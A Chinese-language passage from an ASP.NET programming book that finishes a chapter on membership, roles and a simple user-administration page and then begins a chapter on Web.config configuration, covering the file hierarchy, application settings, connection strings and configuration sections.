我们使用 `System.Web.Security.Roles` 类，该类定义了许多支持角色操作的静态方法，如表 26-9 所述。我们使用 `AddUserToRole` 方法将新账户放入 `users` 组。然后调用 `FormsAuthentication.SetAuthCookie` 创建身份验证 Cookie，并将浏览器重定向到 `/` URL。这在注册过程中并非必需，但这意味着用户会自动登录到应用程序并可以立即开始使用。

**表 26-9.** `Roles` 类定义的方法

| 名称 | 描述 |
| --- | --- |
| `AddUserToRole(user, role)`<br>`AddUserToRoles(user, roles[])`<br>`AddUsersToRole(users[], role)`<br>`AddUsersToRoles(user[], roles[])` | 将一个或多个用户名添加到一个或多个角色中。 |
| `CreateRole(role)` | 创建一个新角色。 |
| `DeleteRole(role)`<br>`DeleteRole(role, throw)` | 删除一个角色。如果请求删除包含用户的角色，`throw` 参数将导致抛出异常。 |
| `DeleteCookie()` | 移除用于缓存用户角色成员身份的 Cookie。（参见第 25 章。） |
| `FindUsersInRole(role, name)` | 查找角色 `role` 中所有包含 `name` 的用户名。`name` 参数被视为子字符串，因此搜索 `Jo` 会匹配到 `Joe` 和 `Joseph` 等。 |
| `GetAllRoles()` | 返回一个包含所有角色的字符串数组。 |
| `GetRolesForUser()`<br>`GetRolesForUser(user)` | 返回一个字符串数组，包含当前已验证用户或指定用户所属的所有角色。 |
| `GetUsersInRole(role)` | 返回指定角色中用户名的字符串数组。 |
| `IsUserInRole(role)`<br>`IsUserInRole(user, role)` | 返回一个 `bool` 值，指示当前已验证用户或指定用户是否属于特定角色。 |
| `RemoveUserFromRole(user, role)`<br>`RemoveUserFromRoles(user, roles[])`<br>`RemoveUsersFromRole(users[], role)`<br>`RemoveUsersFromRoles(users[], roles[])` | 从一个或多个角色中移除一个或多个用户。 |
| `RoleExists(role)` | 如果指定角色存在，则返回 `true`。 |

### 集成注册

最后一步是向 `/Account/Login.aspx` Web 表单添加一个注册链接，以便用户在需要凭据时能够创建新账户。您可以在清单 26-15 中看到我们所做的添加。

**清单 26-15.** 向 `/Account/Login.aspx` Web 表单添加注册链接

```
...
<form id="form1" runat="server">
    <span id="message" class="error" runat="server">
        用户名或密码错误。请重试。
    </span>
    <div><label>用户：</label><input name="user"/></div>
    <div><label>密码：</label><input type="password" name="pass"/></div>
    <div>
        <button name="action" value="login" type="submit">登录</button>
        <a href="Register.aspx">创建账户</a>
    </div>
</form>
...
```

您可以通过启动应用程序并点击新链接来查看注册过程。输入账户详细信息，然后点击 `创建账户` 按钮，即可向成员资格数据库添加新账户。该过程如图 26-4 所示。

![9781430242543_Fig26-04.jpg](img/9781430242543_Fig26-04.jpg)

**图 26-4.** 创建新账户

### 整合所有内容

为了结束本章，我们将创建一个简单的管理工具，用于显示用户列表、他们所属的角色以及他们是否在线。我们还将添加解锁和删除账户的支持。我们在 `Admin` 文件夹中添加了一个名为 `Manage.aspx` 的新 Web 表单，其内容如清单 26-16 所示。

**清单 26-16.** `/Admin/Manage.aspx` 文件的内容

```
<%@ Page Language="C#" AutoEventWireup="true" ViewStateMode="Disabled"
    CodeBehind="Manage.aspx.cs" Inherits="ManagingUsers.Admin.Manage" %>

<!DOCTYPE html>

<html xmlns=" http://www.w3.org/1999/xhtml ">
<head runat="server">
    <title></title>
    <style>
        div {margin: 10px 0;}
        th, td { text-align: left; padding: 5px 5px 5px 0;}
    </style>
</head>
<body>
    <form id="form1" runat="server">
        <h3>管理用户</h3>
        <div>当前有 <%: Membership.GetNumberOfUsersOnline() %> 个用户在线。
```



```html
<div>
    <table>
        <tr>
            <th>名称</th>
            <th>角色</th>
            <th>已锁定</th>
            <th>在线</th>
            <th></th>
            <th></th>
        </tr>
        <asp:Repeater ItemType="ManagingUsers.Admin.UserDetails" SelectMethod="GetUsers" runat="server">
            <ItemTemplate>
                <tr>
                    <td><%# Item.Name %></td>
                    <td><%# Item.Roles %></td>
                    <td><%# Item.Locked %></td>
                    <td><%# Item.Online %></td>
                    <td><button type="submit" name="unlock" value="<%# Item.Name %>">解锁</button></td>
                    <td><button type="submit" name="delete" value="<%# Item.Name %>">删除</button></td>
                </tr>
            </ItemTemplate>
        </asp:Repeater>
    </table>
</div>
```

我们的 Web Form 使用代码块来显示在线用户数量。它使用一个 `Repeater` 控件为 `table` 元素生成行，每一行都包含一个 `UserDetails` 对象的属性值以及一些用于执行操作的按钮。`UserDetails` 对象是从 `GetUsers` 代码隐藏方法中获取的。你可以在清单 26-17 中看到我们是如何定义这个方法（以及 `UserDetails` 类）的，该清单展示了 `/Admin/Manage.aspx.cs` 文件的内容。

**清单 26-17.** `/Admin/Manage.aspx.cs` 文件的内容

```csharp
using System;
using System.Collections.Generic;
using System.Linq;
using System.Web.Security;

namespace ManagingUsers.Admin
{
    public class UserDetails
    {
        public string Name { get; set; }
        public string Roles { get; set; }
        public bool Locked { get; set; }
        public bool Online { get; set; }
    }

    public partial class Manage : System.Web.UI.Page
    {
        protected void Page_Load(object sender, EventArgs e)
        {
            if (IsPostBack)
            {
                if (Request["unlock"] != null)
                {
                    Membership.GetUser(Request["unlock"]).UnlockUser();
                }
                else if (Request["delete"] != null)
                {
                    if (Request["delete"] != Membership.GetUser().UserName)
                    {
                        Membership.DeleteUser(Request["delete"]);
                    }
                }
            }
        }

        public IEnumerable<UserDetails> GetUsers()
        {
            return Membership.GetAllUsers()
                .Cast<MembershipUser>().Select(m => new UserDetails
                {
                    Name = m.UserName,
                    Roles = String.Join(", ", Roles.GetRolesForUser(m.UserName)),
                    Locked = m.IsLockedOut,
                    Online = m.IsOnline
                });
        }
    }
}
```

我们在 `GetUsers` 方法中使用 LINQ 来生成一个 `UserDetails` 对象序列。`GetAllUsers` 方法返回的集合对象不是强类型的，因此我们使用了 `Cast` 方法来创建一个强类型的 `MembershipUser` 对象集合。在其他所有方面，此文件中的代码都基于我们在本章中描述的技术和特性。你可以通过使用 `Jacqui` 账户登录（因为 `Admin` 文件夹中的 Web Form 要求用户属于 `admins` 角色）并请求 `/Admin/Manage.aspx` Web Form 来管理账户。这是一个相当基础（并且，如图 26-5 所示，也很简陋）的管理工具，但你可以看到如何使用成员资格功能来允许一个用户管理其他账户。

![9781430242543_Fig26-05.jpg](img/9781430242543_Fig26-05.jpg)

图 26-5. 使用 `/Admin/Manage.aspx` Web Form 管理用户账户

![image](img/sq.jpg)

**警告** 如果你确实向应用程序添加了管理功能，请确保你的授权策略不允许普通用户访问这些 Web Form。

### 总结

在本章中，我们向你展示了如何使用成员资格功能将用户和角色数据存储在 SQL 数据库中，以及如何使用成员资格类来管理这些数据。我们包含了新的通用提供程序类，这些类不需要预先创建数据库（不同于我们在第 18 章中展示的旧版工具），并且我们构建了大多数 Web 应用程序所需的所有用户功能。在下一章中，我们将向你展示如何使用 `Web.config` 文件来配置应用程序。这看起来可能不是一个有前景的主题，但 `Web.config` 文件只是一个丰富且灵活的配置系统的一部分，这个系统非常值得花时间去理解。

# 第 27 章

![image](img/frontdot.jpg)

## ASP.NET 配置

从本书开始，我们一直在使用 `Web.config` 文件，但没有解释它实际上是如何工作的，以及它如何用于配置 ASP.NET Framework。在本章中，我们将解释 `Web.config` 文件只是一个更大、更灵活的配置系统的一部分。我们将向你展示我们一直在使用的 `Web.config` 文件在其中的位置，如何使用配置系统来定义自定义配置值，以及如何创建你自己的扩展。我们在本章中不会讨论标准的 ASP.NET 配置元素。我们已经在相关功能的上下文中描述了主要的配置设置，并且将在本书的其余部分继续这样做。本章全部关于配置机制以及如何利用它为你带来优势。

### 准备示例项目

对于本章，我们使用 Visual Studio `ASP.NET 空 Web 应用程序` 模板创建了一个名为 `ConfigFiles` 的新项目。我们添加了一个名为 `Default.aspx` 的 Web Form，它将用于显示配置信息。你可以在清单 27-1 中看到该 Web Form 的内容。

**清单 27-1.** `Default.aspx` 文件的内容

```aspx
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="Default.aspx.cs" Inherits="ConfigFiles.Default" %>

<!DOCTYPE html>

<html xmlns="http://www.w3.org/1999/xhtml">
<head runat="server">
    <title></title>
</head>
<body>
    <ul>
        <asp:Repeater SelectMethod="GetConfig" ItemType="System.String" runat="server">
            <ItemTemplate>
                <li><%# Item %></li>
            </ItemTemplate>
        </asp:Repeater>
    </ul>
</body>
</html>
```

这个 Web Form 使用一个 `Repeater` 元素，根据 `GetConfig` 代码隐藏方法返回的数据项生成 `li` 元素。该方法的初始实现只是一个占位符，如清单 27-2 所示，但我们将在本章中用它来演示不同的配置功能。

**清单 27-2.** `Default.aspx.cs` 代码隐藏文件的内容

```csharp
using System.Collections.Generic;
using System.Web.Configuration;

namespace ConfigFiles
{
    public partial class Default : System.Web.UI.Page
    {
        public IEnumerable<string> GetConfig()
        {
            yield return "这是一个占位符。";
        }
    }
}
```

### 理解配置层次结构

我们将从解释 ASP.NET 如何计算应用程序的配置设置开始。大多数时候，我们将配置设置应用于根应用程序文件夹中的 `Web.config` 文件，但这只是 ASP.NET 合并以获取配置信息的配置文件层次结构中的一部分。当我们在 `Web.config` 文件中定义配置元素时，它们会与来自父配置文件中的设置相结合，形成应用程序的最终配置。



### 配置文件层级

在`config`文件中，我们通常是在覆盖层级结构中较高位置文件中已定义的值。在表 27-1 中，我们列出了配置文件及其在层级结构中的位置。

表 27-1. 配置文件层级结构

| 范围 | 名称 | 描述 |
| --- | --- | --- |
| 全局 | `Machine.config` | 这是层级结构中的顶层文件，它定义了我们在示例中使用的配置节，例如`system.web`。对此文件的更改会影响服务器上运行的每个 ASP.NET 应用程序。（有关此文件的位置，请参见下文。） |
| 全局 | `ApplicationHost.config` | 此文件定义了 IIS 或 IIS Express 的配置节和默认值。它位于层级结构的第二层，用于定义特定于应用服务器的节，例如`system.webServer`。（有关此文件的位置，请参见下文。） |
| 全局 | `Web.config` | 这是`Web.config`文件的全局版本。它位于与`Machine.config`文件相同的目录中。它为 ASP.NET 配置元素提供服务器范围的默认值，并位于层级结构的第二层。对此文件的更改会覆盖`Machine.config`中的设置。 |
| 站点 | `Web.config` | ASP.NET 站点是一个可以包含多个应用程序的 IIS 文件夹层次结构。站点根文件夹中的`Web.config`文件为该站点中的所有应用程序设置默认配置。此文件位于层级结构的第三层，用于覆盖全局`Web.config`文件中的设置。 |
| 应用 | `Web.config` | 这是应用程序根文件夹中的`Web.config`文件。它是开发人员最常使用的配置文件，并覆盖站点级`Web.config`中指定的值。 |
| 文件夹 | `location`元素 | 应用级`Web.config`文件中的`location`元素允许我们为由`path`属性指定的应用程序文件夹指定配置设置。我们在第 26 章中使用此功能创建了特定于文件夹的授权策略。 |
| 文件夹 | `Web.config` | 这是添加到应用程序内文件夹中的`Web.config`文件。其效果与应用级`Web.config`文件中的`location`属性相同。 |

我们关心层级结构中文件的顺序，因为 ASP.NET 合并这些文件以创建应用于应用程序的统一配置元素集的方式。ASP.NET 从层级结构顶部的`Machine.config`文件开始——这提供了一个初始的*合并配置*。然后 ASP.NET 移动到层级结构的第二层，处理`ApplicationHost.config`和全局`Web.config`文件。新元素被添加到合并配置中，而合并配置中已存在的元素则用于更改先前定义的设置。此过程继续贯穿层级结构，直到到达应用级`Web.config`文件，元素用于扩展合并配置或替换现有配置值。最后，处理`location`元素和文件夹级`Web.config`文件，为应用程序的各个部分创建特定配置。

![image](img/sq.jpg)

**提示** 随着云服务使用量的增加和托管平台变得更加复杂，我们看到 ASP.NET 站点的使用频率降低。我们不再推荐使用站点，而是倾向于单独安装每个应用程序。

结果是应用程序配置的一致视图，并添加了应用于各个文件夹的配置。层级结构的合并方式可能有点难以理解，因此我们在图 27-1 中说明了不同文件之间的关系。

![9781430242543_Fig27-01.jpg](img/9781430242543_Fig27-01.jpg)

图 27-1. ASP.NET 配置信息的层级结构

如果任何文件缺失，ASP.NET 会跳到层级结构中的下一级。（但是，正如您将了解到的，全局文件定义了后续文件用于定义配置值的结构。）

大多数开发人员使用应用级`Web.config`文件的原因是层级结构中较高的文件不可用，这在托管和云平台中几乎总是如此，并且在私有数据中心运行的 IIS 服务器上也经常如此。

在开发过程中，您有时需要更改全局配置文件以重新创建在生产环境中会遇到的设置。这是因为并非所有配置设置都可以在应用级`Web.config`文件中定义（我们将在本章后面解释原因）。您可以在以下文件夹中找到`Machine.config`和全局`Web.config`文件：

```
C:\Windows\Microsoft.NET\Framework\v4.0.30319\Config
```

如果您使用的是更高版本的.NET 或将 Windows 安装到非标准位置，则路径可能略有不同。您可以在以下文件夹中找到 IIS Express 使用的`ApplicationHost.config`文件，其中`<user>`替换为当前用户的名称：

```
C:\Users\<user>\Documents\IISExpress\config
```

本节中没有具体的示例来演示配置层级结构，但我们将在本章的其余部分回到这个主题，因为它支撑了 ASP.NET 应用程序的许多配置行为。

### 以编程方式获取配置信息

以编程方式获取配置信息通常很有用，尤其是当您扩展了配置以包含自定义元素时（我们稍后将演示）。

要访问配置信息，我们使用`WebConfigurationManager`类，该类定义在`System.Web.Configuration`命名空间中。`WebConfigurationManager`类使得使用配置系统相当容易，但正如我们将解释的，存在一些奇怪之处。我们感兴趣的`WebConfigurationManager`类有五个成员。它们都是`static`的，我们在表 27-2 中进行了描述。

表 27-2. `WebConfigurationManager`类定义的成员

| 名称 | 描述 |
| --- | --- |
| `AppSettings` | 返回用于定义简单应用程序特定设置的键/值对集合。 |
| `ConnectionStrings` | 返回描述连接字符串的`ConnectionStringSettings`对象集合。 |
| `GetWebApplicationSection(section)` | 返回一个对象，可用于获取指定配置节在应用程序级别的信息。即使当前请求针对的是文件夹级别的配置，此方法也会忽略任何文件夹级别的配置。 |
| `GetSection(section)` | 返回一个对象，可用于获取指定配置节在当前请求级别的信息。 |
| `OpenWebConfiguration(path)` | 返回一个`Configuration`对象，该对象反映了当前级别的完整配置。 |

ASP.NET 提供的用于获取配置信息的类也允许您进行修改。我们认为这是一个糟糕的主意——糟糕到我们不打算向您展示如何操作。我们有时会遇到试图在应用程序运行时修改配置的项目，这总是，无一例外地，以糟糕的结局收场。如果您需要动态数据，我们建议使用数据库。

### 使用应用程序设置

*应用程序设置*是键/值对，它们是使用自定义设置扩展应用程序配置的最简单方法。在清单 27-3 中，我们演示了如何定义和使用应用程序设置。



在`Listing 27-3`中，你可以看到我们如何在应用级别的`Web.config`文件中添加了一些应用程序设置。

***Listing 27-3***. 在`Web.config`文件中定义应用程序设置

```
<?xml version="1.0"?>
<configuration>
  <appSettings>
    <add key="defaultCity" value="New York"/>
    <add key="defaultCountry" value="USA"/>
    <add key="defaultLanguage" value="English"/>
  </appSettings>
  
  <system.web>
    <compilation debug="true" targetFramework="4.5" />
    <httpRuntime targetFramework="4.5" />
  </system.web>
</configuration>
```

我们在`appSettings`元素中定义应用程序设置，该元素定义在顶级`configuration`元素内。`appSettings`元素管理一个值的集合，我们使用`add`元素定义了三个新的自定义配置属性：`defaultCity`、`defaultCountry`和`defaultLanguage`。`add`元素定义的属性是`key`和`value`。这类数据通常用于填充新用户的用户配置文件。（有关配置文件数据的详细信息，请参见第 18 章；有关创建用户帐户的详细信息，请参见第 26 章。）

![image](img/sq.jpg) **提示** 不要将应用程序设置与我们在第 18 章中描述的应用程序状态混淆。应用程序设置是用于定义自定义配置值的只读值，而应用程序状态用于在应用程序运行时可以更改的数据值。

要读取应用程序设置，我们读取`WebConfigurationManager.AppSettings`属性的值，该属性返回一个按键索引的集合。你可以在 Listing 27-4 中看到其工作原理，该列表展示了我们如何在`Default.aspx.cs`代码隐藏文件中获取并显示应用程序设置。

***Listing 27-4***. 在`Default.aspx.cs`文件中显示应用程序设置

```
using System.Collections.Generic;
using System.Web.Configuration;

namespace ConfigFiles {
    public partial class Default : System.Web.UI.Page {

        public IEnumerable<string> GetConfig() {
            foreach (string key in WebConfigurationManager.AppSettings) {
                yield return string.Format("{0} = {1}",
                    key, WebConfigurationManager.AppSettings[key]);
            }
        }
    }
}
```

我们使用`yield`关键字生成字符串值，这些值显示应用程序设置的名称及其值。启动应用程序并请求`Default.aspx` Web 窗体的结果如图 27-2 所示。

![9781430242543_Fig27-02.jpg](img/9781430242543_Fig27-02.jpg)

图 27-2. 在`Default.aspx` Web 窗体中显示应用程序设置

![image](img/sq.jpg) **提示** 我们通过代码隐藏方法显示了应用程序设置的值，但你也可以结合`Literal`控件使用一种特殊的代码块来显示值。我们更喜欢这里使用的技术，但你可以在第 12 章中看到代码块技术的简单演示。

### 覆盖应用程序设置

应用程序设置像应用程序配置的任何其他部分一样被合并。这意味着我们可以使用`location`元素或文件夹级别的`Web.config`文件来为应用程序的不同部分定制设置。为了演示其工作原理，我们在项目中添加了一个名为`Admin`的新文件夹，并在其中创建了一个名为`FolderForm.aspx`的新 Web 窗体，其内容如 Listing 27-5 所示。

***Listing 27-5***. `/Admin/FolderForm.aspx`文件的内容

```
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="FolderForm.aspx.cs" Inherits="ConfigFiles.Admin.FolderForm" %>

<!DOCTYPE html>

<html xmlns="http://www.w3.org/1999/xhtml">
<head id="Head1" runat="server">
    <title></title>
</head>
<body>
    <h3>This is /Admin/FolderForm.aspx</h3>
    <ul>
        <asp:Repeater SelectMethod="GetConfig" ItemType="System.String" runat="server">
            <ItemTemplate>
                <li><%# Item %></li>
            </ItemTemplate>
        </asp:Repeater>
    </ul>
</body>
</html>
```

这与我们在`Default.aspx`文件中使用的标记相同，只是添加了一个显示 Web 窗体名称的标题元素。你可以在 Listing 27-6 中看到代码隐藏文件的内容，其中包含我们在`Default.aspx.cs`文件中定义的相同`GetConfig`方法。（有更好的方法来处理高度重复的代码和标记——例如使用控件——但本章我们专注于配置系统，希望保持简单。）

***Listing 27-6***. `/Admin/FolderPage.aspx.cs`代码隐藏文件的内容

```
using System.Collections.Generic;
using System.Web.Configuration;

namespace ConfigFiles.Admin {
    public partial class FolderForm : System.Web.UI.Page {
        public IEnumerable<string> GetConfig() {
            foreach (string key in WebConfigurationManager.AppSettings) {
                yield return string.Format("{0} = {1}",
                    key, WebConfigurationManager.AppSettings[key]);
            }
        }
    }
}
```

为了演示应用程序设置是如何合并的，我们在应用级别的`Web.config`文件中添加了一个`location`元素，如 Listing 27-7 所示。

***Listing 27-7***. 向`Web.config`文件添加一个`location`元素

```
<?xml version="1.0"?>
<configuration>
  <appSettings>
    <add key="defaultCity" value="New York"/>
    <add key="defaultCountry" value="USA"/>
    <add key="defaultLanguage" value="English"/>
  </appSettings>
  
  <system.web>
    <compilation debug="true" targetFramework="4.5" />
    <httpRuntime targetFramework="4.5" />
  </system.web>

  <location path="Admin/FolderForm.aspx">
    <appSettings>
      <add key="defaultCity" value="London"/>
      <add key="defaultTimeZone" value="GMT"/>
    </appSettings>
  </location>
  
</configuration>
```

我们将`location`元素的`path`属性设置为仅应用于我们的新 Web 窗体。在`location`元素内，我们定义了一个`appSettings`元素，并使用`add`元素创建了一个新设置并更改了其中一个现有设置的值。你可以通过启动应用程序并请求`/Admin/FolderForm.aspx` URL 来查看效果，如图 27-3 所示。

![9781430242543_Fig27-03.jpg](img/9781430242543_Fig27-03.jpg)

图 27-3. 在`location`元素中定义应用程序设置的效果

正如我们之前提到的，我们经常在创建新用户帐户时使用应用程序设置来定义配置文件数据的初始值。能够像这样覆盖设置使我们能够根据用于创建帐户的 Web 窗体来改变默认值——这使得使用通用代码自动为不同类型的用户获取正确的值变得容易（例如，因为我们通常使用与普通用户不同的 Web 窗体来创建管理用户）。

![image](img/sq.jpg) **提示** 我们在此示例中枚举了所有应用程序设置，但这并不是你经常需要做的事情。大多数情况下，你会希望使用其键来获取一个值。你可以在下一节中看到相关演示。

### 使用连接字符串

`WebConfigurationManager.`



`ConnectionStrings`属性返回一个`ConnectionStringSettings`对象集合，每个对象代表一个连接字符串。当您编写需要直接连接到数据库（而不是使用像 Entity Framework 这样的抽象层）的代码时，能够读取连接字符串非常有用。为了演示其工作原理，我们在应用程序级别的`Web.config`文件中添加了一个`connectionString`元素，如清单 27-8 所示。

***清单 27-8***. 向`Web.config`文件添加连接字符串

```xml
<?xml version="1.0"?>
<configuration>
  <connectionStrings>
    <add name="DefaultConnection" providerName="System.Data.SqlClient"
         connectionString="Data Source=(localdb)\v11.0;Initial
             Catalog=Membership;Integrated Security=True" />
  </connectionStrings>

  <appSettings>
    <add key="defaultCity" value="New York"/>
    <add key="defaultCountry" value="USA"/>
    <add key="defaultLanguage" value="English"/>
  </appSettings>
  
  <system.web>
    <compilation debug="true" targetFramework="4.5"  />
    <httpRuntime targetFramework="4.5" />
  </system.web>

  <location path="Admin/FolderForm.aspx">
    <appSettings>
      <add key="defaultCity" value="London"/>
      <add key="defaultTimeZone" value="GMT"/>
    </appSettings>
  </location>
  
</configuration>
```

我们使用了第 26 章中描述成员资格数据库的连接字符串。

![image](img/sq.jpg) **注意** 为了在页面上显示，我们不得不将连接字符串分成两行，但在`Web.config`文件中，它必须是一个不间断的单行。这适用于本章中的所有连接字符串。

您可以在清单 27-9 中看到我们如何使用`WebConfigurationManager.ConnectionStrings`属性，该清单显示了对`Default.aspx.cs`代码隐藏文件的更改。

***清单 27-9***. 在`Default.aspx.cs`文件中读取连接字符串

```csharp
using System.Collections.Generic;
using System.Web.Configuration;
using System.Configuration;

namespace ConfigFiles {
    public partial class Default : System.Web.UI.Page {

        public IEnumerable<string> GetConfig() {
            foreach (ConnectionStringSettings con in
                    WebConfigurationManager.ConnectionStrings) {
                yield return string.Format("name: {0}, connectionString: {1}",
                    con.Name, con.ConnectionString);
            }
        }
    }
}
```

`ConnectionStringSettings`类定义在`System.Configuration`命名空间中，并定义了我们在表 27-3 中描述的三个属性。

表 27-3. `ConnectionStringSettings`类定义的属性

| 名称 | 描述 |
| --- | --- |
| `Name` | 对应于`add`元素上的`name`属性 |
| `ProviderName` | 对应于`add`元素上的`providerName`属性 |
| `connectionString` | 对应于`add`元素上的`connectionString`属性 |

连接字符串被视为一个集合，因此由`WebConfigurationManager.ConnectionStrings`属性返回的`ConnectionStringSettings`对象集，是在不同级别定义的`add`、`remove`和`clear`元素按顺序应用的结果。您可以通过启动应用程序并请求`/Default.aspx` URL 来理解我们的意思，如图图 27-4 所示。

![9781430242543_Fig27-04.jpg](img/9781430242543_Fig27-04.jpg)

图 27-4. 枚举配置中的连接字符串

该图显示了两个连接字符串。这是因为`Machine.config`文件包含以下元素：

```xml
...
<connectionStrings>
    <add name="LocalSqlServer" connectionString="data source=.\SQLEXPRESS;Integrated
        Security=SSPI;AttachDBFilename=|DataDirectory|aspnetdb.mdf;User Instance=true"
            providerName="System.Data.SqlClient"/>
</connectionStrings>
...
```

这是整体配置由文件层次结构创建的另一个演示。有时用于在全局级别定义数据库连接，供服务器上的所有应用程序使用。

我们建议避免以这种方式定义连接，因为它会导致选择配置中第一个连接字符串的代码出现问题。毫无疑问，这是代码编写不良的标志，但世界上并不缺少这种情况。我们更倾向于在应用程序级别的`Web.config`文件中使用`clear`元素来移除在更高级别定义的任何连接字符串，如清单 27-10 所示。

***清单 27-10***. 移除在更高级别配置中创建的连接字符串

```xml
...
<connectionStrings>
  <clear/>
  <add name="DefaultConnection" providerName="System.Data.SqlClient"
        connectionString="Data Source=(localdb)\v11.0;Initial
            Catalog=Membership;Integrated Security=True" />
</connectionStrings>
...
```

### 使用连接字符串建立数据库连接

前面的示例向您展示了如何枚举连接字符串，但这并不是您经常需要做的事情。更常见的是，当您获得连接字符串的名称时，需要创建数据库连接。为了演示如何解决这个问题，我们在应用程序级别的`Web.config`文件中添加了一个应用程序设置，指定了我们将使用的连接字符串的名称，如清单 27-11 所示。

***清单 27-11***. 向`Web.config`文件添加应用程序设置

```xml
<?xml version="1.0"?>
<configuration>
  <connectionStrings>
    <clear/>
    <add name="DefaultConnection" providerName="System.Data.SqlClient"
          connectionString="Data Source=(localdb)\v11.0;Initial
              Catalog=Membership;Integrated Security=True" />
  </connectionStrings>

  <appSettings>
    <add key="dbConnectionString" value="DefaultConnection"/>
    <add key="defaultCity" value="New York"/>
    <add key="defaultCountry" value="USA"/>
    <add key="defaultLanguage" value="English"/>
  </appSettings>

  <!-- 为简洁起见，省略了其他配置元素 -->
  
</configuration>
```

在清单 27-12 中，您可以看到我们如何从应用程序设置中获取连接字符串的名称，使用该名称获取连接字符串，然后连接到指定的数据库进行查询。

***清单 27-12***. 获取连接字符串并使用它查询数据库

```csharp
using System.Collections.Generic;
using System.Web.Configuration;
using System.Configuration;
using System.Data;
using System.Data.Common;

namespace ConfigFiles {
    public partial class Default : System.Web.UI.Page {

        public IEnumerable<string> GetConfig() {
            string csName = WebConfigurationManager.AppSettings["dbConnectionString"];
            
            ConnectionStringSettings conString =
                WebConfigurationManager.ConnectionStrings[csName];

            DbConnection dbCon = DbProviderFactories
                .GetFactory(conString.ProviderName).CreateConnection();

            dbCon.ConnectionString = conString.ConnectionString;
            dbCon.Open();

            DbCommand dbCommand = dbCon.CreateCommand();
            dbCommand.CommandText = "SELECT UserName from Users";
            dbCommand.CommandType = CommandType.Text;

            DbDataReader reader = dbCommand.
```



```csharp
ExecuteReader();
while (reader.Read())
{
    yield return reader[0].ToString();
}
dbCon.Close();
```

你可以看到，我们通过名称请求了应用程序设置，然后使用获取到的值同样通过名称请求了连接字符串。`AppSettings` 和 `ConnectionStrings` 属性返回的集合都允许通过键获取值。当你需要直接处理连接字符串时，这就是选择和定位它们的方式。在此示例中，我们使用 `Web.config` 文件中的提供程序类和连接字符串创建了一个数据库连接，并用它来查询成员数据库中的 `Users` 表。我们不建议直接操作成员数据，这仅是对配置功能的演示。我们之所以使用成员数据库，是因为在第 26 章中已经展示了如何创建它。

### 使用配置节

配置文件由*配置节*组成，其中一些节被封装到*配置节组*中。`appSettings` 和 `connectionStrings` 元素是配置节的示例，而 `system.Web` 元素则是节组的示例。

要确定你感兴趣的是哪种元素，需要找到它在配置文件层次结构中的定义位置。例如，假设我们的应用程序需要知道 `compilation` 元素的 `debug` 属性的值，该属性在 `Web.config` 文件中定义如下：

```xml
...
<system.web>
    <compilation debug="true" targetFramework="4.5" />
    <httpRuntime targetFramework="4.5" />
</system.web>
...
```

这是 Visual Studio 创建新项目时添加到 `Web.config` 文件中的元素之一。`system.web` 元素是一个节组，而 `compilation` 元素是一个节。我们是如何知道的？我们需要查看 `Machine.config` 文件，其中定义了大多数重要的配置节和节组，如下所示：

```xml
...
<sectionGroup name="system.web" type="System.Web.Configuration.SystemWebSectionGroup">
    <!-- 为简洁起见，省略了其他配置元素 -->
    <section name="compilation" type="System.Web.Configuration.CompilationSection"
        requirePermission="false"/>
    <!-- 为简洁起见，省略了其他配置元素 -->
</sectionGroup>
...
```

我们移除了定义其他节的元素，并删除了 `type` 属性值中指定类所在程序集的部分。你仍然可以看到这里的基本结构——`sectionGroup` 元素用于定义 `system.web`，而 `section` 元素用于定义 `compilation`。稍后当我们展示如何创建自己的节和节组时，会详细讨论这些元素。

请注意，定义 `compilation` 的 `section` 元素并未指定 `compilation` 元素所定义的属性。这是由 `section` 元素上 `type` 属性指定的类（本例中为 `System.Web.Configuration.CompilationSection`）来处理的。这个类被称为*节处理程序*。你将在后续章节中看到我们如何使用这个类。

#### 获取单个节

从节中获取配置信息的最简单方法是调用 `WebConfigurationManager.GetWebApplicationSection` 或 `GetSection` 方法。这些方法的参数是你感兴趣的节的名称，以相对于 `configuration` 元素的路径形式表示。区别在于，`GetWebApplicationSection` 方法会忽略任何特定于文件夹的配置设置或 `location` 元素，而 `GetSection` 方法则会考虑它们。在本例中，我们关注的是编译节，并且没有使用任何文件夹级别的配置。

因此，我们使用了 `GetWebApplicationSection` 方法，并将节指定为 `system.web/compilation`，如清单 27-13 所示。

***清单 27-13***。使用节处理程序获取配置信息

```csharp
using System.Collections.Generic;
using System.Web.Configuration;

namespace ConfigFiles
{
    public partial class Default : System.Web.UI.Page
    {
        public IEnumerable<string> GetConfig()
        {
            object configObject = WebConfigurationManager
                .GetWebApplicationSection("system.web/compilation");
            CompilationSection sectionHandler = configObject as CompilationSection;
            if (sectionHandler != null)
            {
                yield return string.Format("debug = {0}", sectionHandler.Debug);
                yield return string.Format("targetFramework = {0}",
                    sectionHandler.TargetFramework);
                yield return string.Format("batch = {0}", sectionHandler.Batch);
            }
            else
            {
                yield return string.Format("Unexpected object type: {0}",
                    configObject.GetType());
            }
        }
    }
}
```

`GetWebApplicationSection` 方法返回的结果是一个 `object`，我们需要负责将其转换为 `section` 元素指定的类型。这是查找所需配置信息的 `section` 元素的另一个原因。你需要知道 `WebConfigurationManager` 类会返回哪个节处理程序类。（我们认为这是一个糟糕的设计，处理配置数据的笨拙性促使许多开发人员使用不太合适的替代方案，例如静态定义的值或应用程序数据。）

![image](img/sq.jpg) **提示** 你可以在 `System.Web.Configuration` 命名空间中找到所有 ASP.NET 特定节的节处理程序。一些节使用范围更广，它们的处理程序类位于 `System.Configuration` 命名空间中。

在清单 27-13 中，我们小心地将从 `GetWebApplicationSection` 方法返回的对象转换为 `CompilationSection` 类型，这是 `Machine.config` 文件中 `compilation` 节的 `section` 元素指定的处理程序类。然后，我们可以读取配置值，这些值可通过 `CompilationSection` 类的属性获得。在清单中，我们返回了 `Debug`、`TargetFramework` 和 `Batch` 属性的值，这些属性分别返回 `debug`、`targetFramework` 和 `batch` 属性的值。`debug` 和 `targetFramework` 属性的值在应用程序级别的 `Web.config` 文件中指定，但 `batch` 值未指定，因此使用了默认值。当我们展示如何创建自己的配置节时，会解释其工作原理。

![image](img/sq.jpg) **提示** 你也可以使用 `HttpContext.GetSection` 方法获取配置节，该方法等同于 `WebConfigurationManager.GetWebApplicationSection` 方法。我们喜欢使用 `WebConfigurationManager` 类，但这只是个人偏好。

你可以通过启动应用程序并请求 `Default.aspx` Web 窗体来查看我们如何显示节值，如图 27-5 所示。

![9781430242543_Fig27-05.jpg](img/9781430242543_Fig27-05.jpg)

图 27-5。显示配置节值

